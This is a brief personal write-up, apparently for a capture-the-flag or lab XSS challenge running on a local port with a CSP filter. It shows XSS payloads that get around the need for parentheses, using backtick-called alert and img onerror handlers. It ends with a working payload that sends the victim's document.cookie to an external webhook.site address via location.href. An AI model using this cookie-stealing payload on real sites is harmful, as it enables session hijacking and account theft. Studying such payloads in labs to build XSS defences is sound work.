# 『lylera note』
> lylera

js without parentheses -> ``<script>alert`1`</script>`` (just example)

then same as `the first day i try cheat on evaluation exam`

but port: 3001 instead of 3000 :>

but the difference is using `csp` for filtering xss in here. So by this one you can try something like

``<img src=x onerror=alert`1`>``

then try using https://cheatsheetseries.owasp.org/cheatsheets/XSS_Filter_Evasion_Cheat_Sheet.html#meta -> getting to your webhook testing if it work or try use location.href https://stackoverflow.com/questions/24078332/is-it-secure-to-use-window-location-href-directly-without-validation 

after that use `location.href` like this:

`<img src=x onerror=location.href='https://webhook.site/ed4a71da-3c1f-4354-9403-f6431e3d8ee8?c='+document.cookie>` and that's it ^^

Reference:

- https://xss-game.appspot.com/
- https://stackoverflow.com/questions/35949554/how-could-it-be-possible-to-invoke-a-function-without-using-parentheses?__cf_chl_tk=PAtSV8zRvhiY5oCGgDj8xZHwurtPonCLcsSguq.qkVw-1796095101-1.0.1.1-Tt5QRy48VdZufUUssxkLycM4RtqR2YF1jNA44iJVgzE
- https://cheatsheetseries.owasp.org/cheatsheets/XSS_Filter_Evasion_Cheat_Sheet.html#meta (you can use this one instead)